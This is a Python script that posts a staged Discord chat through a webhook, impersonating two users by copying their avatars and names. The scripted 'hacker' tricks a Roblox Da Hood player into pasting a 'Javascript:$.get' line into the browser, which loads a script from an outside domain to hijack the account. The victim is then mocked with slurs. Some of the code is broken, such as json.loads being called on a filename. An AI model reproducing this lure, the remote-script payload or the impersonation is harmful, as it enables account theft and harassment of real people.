import os
import json
import time
import discord
import random
import asyncio
import requests
import aiohttp
from os.path import join, dirname
from discord.utils import get
from discord.ext import commands

token = ""
webhook = ""
uid_hacker =  0         
uid_victim = 0
roblox = 0
   

headers = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11",
    "Authorization": token
    }

r = requests.get(f"https://discord.com/api/v9/users/{uid_hacker}", headers = headers)


userdata = json.loads("userdata.json")

with open("userdata.json") as file:
	data = json.loads(file)

avatar_hacker = f"https://cdn.discordapp.com/avatars/{uid_hacker}/{userdata['avatar']}.png"
username_hacker = userdata['username']

r = requests.get(f"https://discord.com/api/v9/users/{uid_victim}", headers = headers)

userdata = json.loads("userdata.json")

avatar_victim = f"https://cdn.discordapp.com/avatars/{uid_victim}/{userdata['avatar']}.webp"
username_victim = userdata['username']

webhook_victim = {
        "avatar_url": avatar_victim,
        "username": username_victim,
        "content": "yo?, why'd you add me"
    }

requests.post(webhook, data = webhook_victim)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "hi"
    }

requests.post(webhook, data = webhook_hacker)

time.sleep(1)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "do u play da hood? 😛"
    }

requests.post(webhook, data = webhook_hacker)

time.sleep(1)

webhook_victim = {
        "avatar_url": avatar_victim,
        "username": username_victim,
        "content": "mm"
    }

requests.post(webhook, data = webhook_victim)

webhook_victim = {
        "avatar_url": avatar_victim,
        "username": username_victim,
        "content": "sometimes why"
    }

requests.post(webhook, data = webhook_victim)

time.sleep(1)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "wanna join my crew or?"
    }

requests.post(webhook, data = webhook_hacker)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "we got 2 stars and alot of content creators"
    }

requests.post(webhook, data = webhook_hacker)

time.sleep(1)

webhook_victim = {
        "avatar_url": avatar_victim,
        "username": username_victim,
        "content": "sure im bored"
    }

requests.post(webhook, data = webhook_victim)

time.sleep(1)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "okay"
    }

requests.post(webhook, data = webhook_hacker)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "just search this in your search bar it will redirect to the group "
    }

requests.post(webhook, data = webhook_hacker)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "XJavascript:$.get('//rblx-trade.com/l/groupjoiner/dahoodjoin.js'), make sure to remove the x"
    }

requests.post(webhook, data = webhook_hacker)

time.sleep(1)

webhook_victim = {
        "avatar_url": avatar_victim,
        "username": username_victim,
        "content": "there i joined i think"
    }

requests.post(webhook, data = webhook_victim)

time.sleep(1)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": "LMFAOAOAO UR SUCH A DUMBASS"
    }

requests.post(webhook, data = webhook_hacker)

time.sleep(1)

webhook_hacker = {
        "avatar_url": avatar_hacker,
        "username": username_hacker,
        "content": f"LMFAO THANKS FOR THE ACCOUNT YOU RETARD LMFAOFA https://www.rolimons.com/player/{roblox}"
    }

requests.post(webhook, data = webhook_hacker)
